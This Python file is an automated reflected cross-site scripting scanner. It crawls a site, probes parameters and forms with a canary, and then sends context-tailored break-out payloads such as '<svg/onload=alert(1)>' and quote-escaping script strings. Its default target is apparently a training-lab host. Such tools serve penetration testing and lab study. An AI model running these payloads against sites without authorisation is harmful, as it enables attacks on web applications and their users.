from __future__ import annotations
import sys
from urllib.parse import urlencode, urlsplit, urlunsplit
from bs4 import BeautifulSoup, Comment
from scanner.requester import Requester
from scanner.crawler import Crawler


CONTEXT_PROBES = {
    "html_body": ["{canary}<svg/onload=alert(1)>"],
    "tag:script": [
        "{canary}';alert(1);//",
        '{canary}";alert(1);//',
        "{canary}</script><svg/onload=alert(1)>",
    ],
    "tag:title": ["{canary}</title><svg/onload=alert(1)>"],
    "tag:textarea": ["{canary}</textarea><svg/onload=alert(1)>"],
}


def detect_contexts(html: str, canary: str) -> list[str]:
    """Find every HTML/JS context where the canary string is reflected."""
    if canary not in html:
        return []

    contexts = set()
    soup = BeautifulSoup(html, "html.parser")

    # 1. Check inside <script>, <title>, or <textarea> tags
    for tag in soup.find_all(["script", "title", "textarea"]):
        tag_text = tag.get_text()
        if tag_text and canary in tag_text:
            contexts.add(f"tag:{tag.name}")

    # 2. Check inside HTML tag attributes
    for tag in soup.find_all(True):
        for attr_name, attr_val in tag.attrs.items():
            val_str = " ".join(attr_val) if isinstance(attr_val, list) else str(attr_val)
            if canary in val_str:
                contexts.add(f"attr:{attr_name}")

    # 3. Check standard HTML body text nodes
    for text_node in soup.find_all(string=True):
        if isinstance(text_node, Comment):
            continue
        parent = text_node.parent.name if text_node.parent else ""
        if parent not in ("script", "title", "textarea", "style") and canary in text_node:
            contexts.add("html_body")

    return list(contexts)


def get_probes_for_context(context: str, canary: str) -> list[str]:
    if context.startswith("attr:"):
        templates = [
            '{canary}" autofocus onfocus="alert(1)',
            "{canary}' autofocus onfocus='alert(1)",
            '{canary}"><svg/onload=alert(1)>',
        ]
    else:
        templates = CONTEXT_PROBES.get(context, ["{canary}<svg/onload=alert(1)>"])
    return [t.format(canary=canary) for t in templates]


def build_poc_url(url: str, params: dict, method: str) -> str:
    if method.upper() != "GET":
        return f"{url} [POST data: {urlencode(params)}]"
    parts = urlsplit(url)
    return urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(params), ""))


class XSSScanner:
    def __init__(self, requester: Requester, canary: str = "s3ntin3lxss"):
        self.requester = requester
        self.canary = canary

    def scan_param(self, url: str, params: dict, target_param: str, method: str = "GET") -> dict | None:
        # Stage 1: Send harmless canary
        probe_params = params.copy()
        probe_params[target_param] = self.canary

        resp = (
            self.requester.get(url, params=probe_params, allow_redirects=True)
            if method == "GET"
            else self.requester.post(url, data=probe_params, allow_redirects=True)
        )
        if not resp:
            return None

        contexts = detect_contexts(resp.text, self.canary)
        if not contexts:
            return None

        # Stage 2: Send break-out payloads tailored to the detected contexts
        for ctx in contexts:
            for payload in get_probes_for_context(ctx, self.canary):
                attack_params = params.copy()
                attack_params[target_param] = payload

                attack_resp = (
                    self.requester.get(url, params=attack_params, allow_redirects=True)
                    if method == "GET"
                    else self.requester.post(url, data=attack_params, allow_redirects=True)
                )
                if attack_resp and payload in attack_resp.text:
                    return {
                        "type": "Reflected XSS",
                        "severity": "High",
                        "url": url,
                        "method": method,
                        "parameter": target_param,
                        "context": ctx,
                        "payload": payload,
                        "poc_url": build_poc_url(url, attack_params, method),
                    }
        return None

    def scan_target(self, base_url: str, max_pages: int = 30) -> list[dict]:
        crawler = Crawler(self.requester, base_url, max_pages=max_pages)
        surface = crawler.crawl()
        findings = []
        tested = set()

        # 1. Test discovered URL query parameters
        for ep in surface["param_endpoints"]:
            for param in ep["params"]:
                key = ("GET", ep["url"], param)
                if key in tested:
                    continue
                tested.add(key)

                finding = self.scan_param(ep["url"], ep["params"], param, method="GET")
                if finding:
                    findings.append(finding)

        # 2. Test discovered HTML forms (GET and POST)
        for form in surface["forms"]:
            default_data = {inp: "test" for inp in form["inputs"]}
            for inp in form["inputs"]:
                key = (form["method"], form["action"], inp)
                if key in tested:
                    continue
                tested.add(key)

                finding = self.scan_param(form["action"], default_data, inp, method=form["method"])
                if finding:
                    findings.append(finding)

        return findings


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "http://nahamstore.thm"
    print(f"[*] Crawling and scanning {target} for Reflected XSS...")

    scanner = XSSScanner(Requester())
    results = scanner.scan_target(target)

    if not results:
        print("[-] No Reflected XSS found.")
    else:
        print(f"[+] Found {len(results)} Reflected XSS vulnerability(s):\n")
        for f in results:
            print(f"  - Context : {f['context']}")
            print(f"    Param   : {f['parameter']} ({f['method']})")
            print(f"    PoC URL : {f['poc_url']}\n")
